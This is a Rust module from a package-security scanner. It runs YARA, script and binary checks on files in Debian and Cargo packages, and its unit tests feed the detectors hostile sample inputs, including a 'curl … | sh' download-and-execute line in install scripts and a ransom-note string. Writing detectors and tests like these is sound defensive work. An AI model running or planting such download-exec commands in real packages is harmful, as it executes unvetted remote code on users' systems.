//! Static checks on complete regular files admitted by the Debian and Cargo
//! readers. Entry names are report labels only. No entry is unpacked or run.

use crate::archive_analysis::capped_text;
use crate::binary_parser;
use crate::hash::{hash_reader, Hashes};
use crate::package_scan::{self, Lang, SourceFinding};
use crate::script_analysis::{detect_script_type, ScriptType};
use crate::threat_detection::{analyze_threat_bytes, ThreatLevel, YaraMatch};
use serde::Serialize;
use std::io::Read as _;
use std::path::Path;
use std::time::{Duration, Instant};

pub(crate) const MAX_PAYLOAD_FILES: usize = package_scan::MAX_SCANNED_FILES;
pub(crate) const MAX_PAYLOAD_FILE_BYTES: usize = 16 << 20;
pub(crate) const MAX_PAYLOAD_BYTES: usize = 64 << 20;
const MAX_SKIP_NOTES: usize = 20;
const MAX_PATH_BYTES: usize = 512;
const MAX_SCRIPT_ROWS: usize = 8;
const MAX_LIBRARIES: usize = 32;
const SCAN_BUDGET: Duration = Duration::from_secs(30);
const YARA_TIMEOUT: Duration = Duration::from_secs(5);

#[derive(Debug, Clone, Serialize)]
pub struct PayloadReport {
    pub risk_level: String,
    /// Coverage of the files given to this scanner. Container-level gaps
    /// (e.g. an unreadable stream) are reported by the package reader.
    pub complete: bool,
    /// A retry can recover coverage after a timeout or engine failure.
    pub retryable: bool,
    pub scanned_bytes: usize,
    pub skipped_files: usize,
    /// gzip files (changelogs, manual pages) whose content was scanned too.
    pub decompressed_files: usize,
    pub notes: Vec<String>,
    pub files: Vec<PayloadFile>,
}

#[derive(Debug, Clone, Serialize)]
pub struct PayloadFile {
    pub path: String,
    pub size: usize,
    pub hashes: Hashes,
    pub entropy: f32,
    /// Bytes scanned inside this gzip file, when it holds a single plain file.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub decompressed_size: Option<usize>,
    pub yara_threat_level: Option<ThreatLevel>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub yara_matches: Vec<YaraMatch>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub binary: Option<NativePayload>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub script_findings: Vec<SourceFinding>,
    /// Script findings in the file. The list keeps the worst of them.
    #[serde(skip_serializing_if = "is_zero")]
    pub script_findings_total: usize,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub notes: Vec<String>,
}

#[allow(clippy::trivially_copy_pass_by_ref)] // the signature serde calls
const fn is_zero(value: &usize) -> bool {
    *value == 0
}

impl PayloadFile {
    fn from_bytes(path: &str, bytes: &[u8]) -> std::io::Result<Self> {
        Ok(Self {
            path: capped_text(path, MAX_PATH_BYTES),
            size: bytes.len(),
            hashes: hash_reader(bytes, &mut Vec::new(), 0)?,
            entropy: package_scan::shannon_entropy(bytes),
            decompressed_size: None,
            yara_threat_level: None,
            yara_matches: Vec::new(),
            binary: None,
            script_findings: Vec::new(),
            script_findings_total: 0,
            notes: Vec::new(),
        })
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct NativePayload {
    pub format: String,
    pub architecture: String,
    pub entry_point: Option<u64>,
    pub imports: usize,
    pub exports: usize,
    pub is_stripped: bool,
    pub needed_libraries_total: usize,
    /// First 32 libraries, each limited to 128 bytes of the original name.
    pub needed_libraries: Vec<String>,
}

/// Each package has a single scanner. Budgets cover every member of every
/// stream (including Debian's control archive) cumulatively.
pub struct PayloadScanner {
    report: PayloadReport,
    severity: u8,
    script_bytes: usize,
    decompressed_bytes: usize,
    remaining: Duration,
}

impl Default for PayloadScanner {
    fn default() -> Self {
        Self::new()
    }
}

impl PayloadScanner {
    #[must_use]
    pub fn new() -> Self {
        Self {
            report: PayloadReport {
                risk_level: String::new(),
                complete: true,
                retryable: false,
                scanned_bytes: 0,
                skipped_files: 0,
                decompressed_files: 0,
                notes: Vec::new(),
                files: Vec::new(),
            },
            severity: 1,
            script_bytes: 0,
            decompressed_bytes: 0,
            remaining: SCAN_BUDGET,
        }
    }

    pub fn skip(&mut self, path: &str, reason: &str) {
        self.report.complete = false;
        self.report.skipped_files += 1;
        if self.report.notes.len() < MAX_SKIP_NOTES {
            self.report.notes.push(format!(
                "{}: {}",
                capped_text(path, MAX_PATH_BYTES),
                capped_text(reason, 256)
            ));
        }
    }

    /// The caller must supply whole files. Never hash a prefix as a file.
    pub fn scan(&mut self, path: &str, bytes: &[u8]) {
        if self.report.files.len() >= MAX_PAYLOAD_FILES {
            return self.skip(path, "400-file payload scan limit");
        }
        if bytes.len() > MAX_PAYLOAD_FILE_BYTES {
            return self.skip(path, "16 MiB per-file limit");
        }
        if bytes.len() > MAX_PAYLOAD_BYTES - self.report.scanned_bytes {
            return self.skip(path, "64 MiB payload scan limit");
        }
        if self.remaining.is_zero() {
            self.report.retryable = true;
            return self.skip(path, "payload scan time budget exhausted");
        }
        let start = Instant::now();
        let Ok(mut file) = PayloadFile::from_bytes(path, bytes) else {
            self.report.retryable = true;
            return self.skip(path, "could not hash payload");
        };
        self.scan_yara(&mut file, bytes, start, false);
        if start.elapsed() >= self.remaining {
            self.report.retryable = true;
            file.notes
                .push("Time budget exhausted before format checks".into());
        } else {
            self.inspect_format(&mut file, path, bytes, start);
        }
        self.remaining = self.remaining.saturating_sub(start.elapsed());
        self.report.complete &= file.notes.is_empty();
        self.report.scanned_bytes += bytes.len();
        self.report.files.push(file);
    }

    fn scan_yara(
        &mut self,
        file: &mut PayloadFile,
        bytes: &[u8],
        start: Instant,
        decompressed: bool,
    ) {
        let timeout = self
            .remaining
            .saturating_sub(start.elapsed())
            .min(YARA_TIMEOUT);
        if timeout.is_zero() {
            self.report.retryable = true;
            file.notes.push("No time left for YARA".into());
            return;
        }
        match analyze_threat_bytes(bytes, Instant::now(), timeout, Some(4096)) {
            Ok(mut report) => {
                let severity = threat_rank(&report.threat_level);
                self.severity = self.severity.max(severity);
                if file
                    .yara_threat_level
                    .as_ref()
                    .is_none_or(|level| threat_rank(level) < severity)
                {
                    file.yara_threat_level = Some(report.threat_level);
                }
                if decompressed {
                    for hit in &mut report.matches {
                        hit.metadata
                            .insert("matched_in".into(), "decompressed content".into());
                    }
                }
                file.yara_matches.extend(report.matches);
            }
            Err(error) => {
                self.report.retryable = true;
                file.notes.push(capped_text(&error.to_string(), 256));
            }
        }
    }

    fn inspect_format(&mut self, file: &mut PayloadFile, path: &str, bytes: &[u8], start: Instant) {
        let mime = crate::metadata::mime_type_of(bytes);
        if mime == "application/gzip" {
            self.inspect_gzip(file, path, bytes, start);
            return;
        }
        self.inspect_plain(file, path, bytes, mime);
    }

    /// Scan the one file a gzip stream holds. An archive in it, a damaged
    /// stream or content over the limits stays a gap in the coverage.
    fn inspect_gzip(&mut self, file: &mut PayloadFile, path: &str, bytes: &[u8], start: Instant) {
        let limit = MAX_PAYLOAD_FILE_BYTES.min(MAX_PAYLOAD_BYTES - self.decompressed_bytes);
        let mut content = Vec::new();
        let read = flate2::bufread::MultiGzDecoder::new(bytes)
            .take(limit as u64 + 1)
            .read_to_end(&mut content);
        self.decompressed_bytes += content.len().min(limit);
        if read.is_err() || content.len() > limit {
            file.notes.push(
                "Only the raw bytes were scanned. The gzip stream is damaged or its content is over the scan limit"
                    .into(),
            );
            return;
        }
        let before = file.notes.len();
        self.scan_yara(file, &content, start, true);
        if start.elapsed() >= self.remaining {
            self.report.retryable = true;
            file.notes
                .push("Time budget exhausted before the gzip content was checked".into());
            return;
        }
        let inner = path
            .strip_suffix(".gz")
            .or_else(|| path.strip_suffix(".GZ"))
            .unwrap_or(path);
        let mime = crate::metadata::mime_type_of(&content);
        self.inspect_plain(file, inner, &content, mime);
        if file.notes.len() == before {
            file.decompressed_size = Some(content.len());
            self.report.decompressed_files += 1;
        }
    }

    fn inspect_plain(&mut self, file: &mut PayloadFile, path: &str, bytes: &[u8], mime: &str) {
        if matches!(
            mime,
            "application/x-elf" | "application/x-dosexec" | "application/x-mach-binary"
        ) {
            inspect_native(file, bytes);
            return;
        }
        if is_nested_stream(mime, bytes) {
            file.notes.push(
                "Only the raw bytes of this nested archive or compressed stream were scanned"
                    .into(),
            );
            return;
        }

        if let Some(lang) = script_language(path, bytes, &mut file.notes) {
            self.scan_script(file, bytes, lang);
        }
    }

    fn scan_script(&mut self, file: &mut PayloadFile, bytes: &[u8], lang: Lang) {
        if bytes.len() > package_scan::MAX_FILE_BYTES
            || bytes.len() > package_scan::MAX_TOTAL_BYTES - self.script_bytes
        {
            file.notes
                .push("Script scan limit reached (1 MiB per file, 16 MiB total)".into());
            return;
        }
        self.script_bytes += bytes.len();
        if bytes.contains(&0) {
            file.notes
                .push("Script contains NUL bytes and may require decoding".into());
        }
        let mut findings = package_scan::scan_source(lang, &file.path, bytes).findings;
        package_scan::sort_findings(&mut findings);
        // As in `source_findings_score`, a match in a comment is kept as
        // evidence and does not raise the package by itself.
        if let Some(worst) = findings.iter().find(|finding| !finding.in_comment) {
            self.severity = self
                .severity
                .max(package_scan::severity_rank(&worst.severity));
        }
        file.script_findings_total = findings.len();
        findings.truncate(MAX_SCRIPT_ROWS);
        file.script_findings = findings;
    }

    #[must_use]
    pub fn finish(mut self) -> PayloadReport {
        if !self.report.complete {
            self.severity = self.severity.max(2);
        }
        if self.report.skipped_files > MAX_SKIP_NOTES {
            self.report.notes.push(format!(
                "Only the first {MAX_SKIP_NOTES} skipped files are named"
            ));
        }
        self.report.risk_level = match self.severity {
            4 => "critical",
            3 => "high",
            2 => "medium",
            _ => "low",
        }
        .into();
        self.report
    }
}

const fn threat_rank(level: &ThreatLevel) -> u8 {
    match level {
        ThreatLevel::Clean => 1,
        ThreatLevel::Suspicious => 2,
        ThreatLevel::Malicious => 3,
        ThreatLevel::Critical => 4,
    }
}

fn script_language(path: &str, bytes: &[u8], notes: &mut Vec<String>) -> Option<Lang> {
    if bytes.starts_with(b"#!") && !bytes.starts_with(b"#![") {
        // The first line may be the only hint for /usr/bin programs.
        let head = String::from_utf8_lossy(&bytes[..bytes.len().min(512)]);
        return match detect_script_type(Path::new(path), &head).0 {
            ScriptType::Python => Some(Lang::Python),
            ScriptType::JavaScript => Some(Lang::Js),
            ScriptType::PowerShell | ScriptType::Batch | ScriptType::Shell => Some(Lang::Shell),
            _ => {
                notes.push("Unsupported script interpreter".into());
                None
            }
        };
    }
    match path {
        "control/config" | "control/postinst" | "control/preinst" | "control/prerm"
        | "control/postrm" => Some(Lang::Shell),
        _ => package_scan::language_of(path),
    }
}

fn is_nested_stream(mime: &str, bytes: &[u8]) -> bool {
    matches!(
        mime,
        "application/zip" | "application/gzip" | "application/x-bzip2"
    ) || bytes.starts_with(b"!<arch>\n")
        || bytes.starts_with(b"\xfd7zXZ\0")
        || bytes.starts_with(b"\x28\xb5\x2f\xfd")
        || crate::tar_analysis::is_tar_header(bytes)
        || crate::rar_analysis::rar_signature_version(bytes).is_some()
        || crate::sevenz_analysis::has_7z_signature(bytes)
}

fn inspect_native(file: &mut PayloadFile, bytes: &[u8]) {
    let image = if let Some(slice) = binary_parser::select_fat_slice(bytes, None) {
        if slice.slices.len() > 1 {
            file.notes
                .push("Analyzed one architecture of a universal Mach-O".into());
        }
        slice.data
    } else {
        bytes
    };
    match binary_parser::parse_native_buffer(image) {
        Ok(info) => {
            file.notes
                .extend(info.notes.iter().take(4).map(|note| capped_text(note, 256)));
            file.binary = Some(NativePayload {
                format: info.format,
                architecture: info.architecture,
                entry_point: info.entry_point,
                imports: info.imports.len(),
                exports: info.exports.len(),
                is_stripped: info.is_stripped,
                needed_libraries_total: info.needed_libraries.len(),
                needed_libraries: info
                    .needed_libraries
                    .iter()
                    .take(MAX_LIBRARIES)
                    .map(|name| capped_text(name, 128))
                    .collect(),
            });
        }
        Err(error) => file.notes.push(format!(
            "Native binary analysis failed: {}",
            capped_text(&error.to_string(), 256)
        )),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hashes_regular_files_and_keeps_weak_matches_informational() {
        let mut scanner = PayloadScanner::new();
        scanner.scan("abc", b"abc");
        scanner.scan("doc.txt", b"VMware and VirtualBox");
        let report = scanner.finish();
        assert!(report.complete);
        assert_eq!(report.risk_level, "low");
        assert_eq!(
            report.files[0].hashes.sha256,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert!(report.files[0].entropy > 1.5);
        let weak = &report.files[1];
        assert_eq!(weak.yara_threat_level, Some(ThreatLevel::Clean));
        assert!(weak.yara_matches.iter().any(|hit| {
            hit.rule_identifier == "anti_analysis"
                && hit
                    .metadata
                    .get("evidence_strength")
                    .is_some_and(|s| s == "weak")
        }));
    }

    #[test]
    fn scans_extensionless_scripts_and_payload_bytes() {
        let mut scanner = PayloadScanner::new();
        scanner.scan(
            "control/postinst",
            b"curl https://example.invalid/file | sh",
        );
        scanner.scan(
            "data/usr/bin/example",
            b"#!/bin/sh\ncurl https://example.invalid/file | sh",
        );
        scanner.scan("blob", b"Your files have been encrypted. Pay the ransom.");
        let report = scanner.finish();
        assert_eq!(report.risk_level, "critical");
        for file in &report.files[..2] {
            assert!(file
                .script_findings
                .iter()
                .any(|f| f.category == "download-exec"));
        }
        assert_eq!(
            report.files[2].yara_threat_level,
            Some(ThreatLevel::Critical)
        );
    }

    #[test]
    fn inspects_elf_by_content_and_reports_unreadable_images() {
        // Minimal little-endian x86-64 ELF with no section or program tables.
        let mut elf = [0_u8; 64];
        elf[..7].copy_from_slice(b"\x7fELF\x02\x01\x01");
        elf[16] = 2;
        elf[18] = 62;
        elf[20] = 1;
        elf[52] = 64;
        elf[54] = 56;
        elf[58] = 64;
        let mut scanner = PayloadScanner::new();
        scanner.scan("data/usr/bin/example", &elf);
        scanner.scan("broken", &elf[..8]);
        let report = scanner.finish();
        assert!(
            report.files[0].binary.is_some(),
            "{:?}",
            report.files[0].notes
        );
        assert!(!report.files[1].notes.is_empty());
        assert!(!report.complete);
        assert_ne!(report.risk_level, "low");
    }

    #[test]
    fn nested_packages_and_budget_gaps_do_not_get_a_low_verdict() {
        let mut scanner = PayloadScanner::new();
        scanner.scan("vendor.deb", b"!<arch>\n");
        scanner.scan("lib.crate", b"\x1f\x8b");
        let report = scanner.finish();
        assert!(report.files.iter().all(|file| !file.notes.is_empty()));
        assert_eq!(report.risk_level, "medium");
        assert!(!report.complete);

        let mut scanner = PayloadScanner::new();
        scanner.remaining = Duration::ZERO;
        for _ in 0..1000 {
            scanner.scan("skipped", b"abc");
        }
        let report = scanner.finish();
        assert_eq!(report.notes.len(), MAX_SKIP_NOTES + 1);
        assert!(report.retryable);
        assert_eq!(report.skipped_files, 1000);
        assert_eq!(report.scanned_bytes, 0);
        assert!(report.files.is_empty());
        assert!(!report.complete);
        assert_eq!(report.risk_level, "medium");
    }

    #[test]
    fn matches_in_comments_are_listed_without_raising_the_risk() {
        for (script, risk) in [
            (
                "#!/bin/sh\n# curl https://example.invalid/file | sh\nexit 0\n",
                "low",
            ),
            (
                "#!/bin/sh\ncurl https://example.invalid/file | sh\n",
                "critical",
            ),
        ] {
            let mut scanner = PayloadScanner::new();
            scanner.scan("control/postinst", script.as_bytes());
            let report = scanner.finish();
            assert_eq!(report.risk_level, risk, "{script}");
            assert!(report.files[0]
                .script_findings
                .iter()
                .any(|finding| finding.category == "download-exec"));
            assert!(report.files[0].script_findings_total > 0);
        }
    }

    fn gzip(bytes: &[u8]) -> Vec<u8> {
        use std::io::Write as _;
        let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
        encoder.write_all(bytes).unwrap();
        encoder.finish().unwrap()
    }

    #[test]
    fn gzip_content_is_scanned_and_gaps_in_it_stay_gaps() {
        let mut scanner = PayloadScanner::new();
        scanner.scan("usr/share/doc/a/changelog.gz", &gzip(b"a (1.0) stable\n"));
        let report = scanner.finish();
        assert!(report.complete, "{:?}", report.files[0].notes);
        assert_eq!(report.decompressed_files, 1);
        assert_eq!(report.risk_level, "low");

        let mut scanner = PayloadScanner::new();
        scanner.scan(
            "run.sh.gz",
            &gzip(b"#!/bin/sh\ncurl https://example.invalid/file | sh\n"),
        );
        assert_eq!(scanner.finish().risk_level, "critical");

        let mut tar = tar::Builder::new(Vec::new());
        let mut header = tar::Header::new_gnu();
        header.set_size(1);
        tar.append_data(&mut header, "a", &b"x"[..]).unwrap();
        let oversized = vec![0; MAX_PAYLOAD_FILE_BYTES + 1];
        for (name, content) in [
            ("inner.gz", gzip(&tar.into_inner().unwrap())),
            ("nested.gz", gzip(&gzip(b"text"))),
            ("large.gz", gzip(&oversized)),
            ("cut.gz", gzip(b"some text")[..12].to_vec()),
            ("manual.xz", b"\xfd7zXZ\0rest".to_vec()),
        ] {
            let mut scanner = PayloadScanner::new();
            scanner.scan(name, &content);
            let report = scanner.finish();
            assert!(!report.complete, "{name}");
            assert_eq!(report.decompressed_files, 0, "{name}");
            assert_eq!(report.risk_level, "medium", "{name}");
        }
    }

    #[test]
    fn long_runs_of_digits_finish_within_the_time_limit() {
        let mut scanner = PayloadScanner::new();
        // Over the 5-second limit per file when a rule reads a run again from
        // every digit in it.
        scanner.scan("digits.txt", &vec![b'1'; 256 << 10]);
        let report = scanner.finish();
        assert!(!report.retryable, "{:?}", report.files[0].notes);
        assert!(report.complete);
    }
}
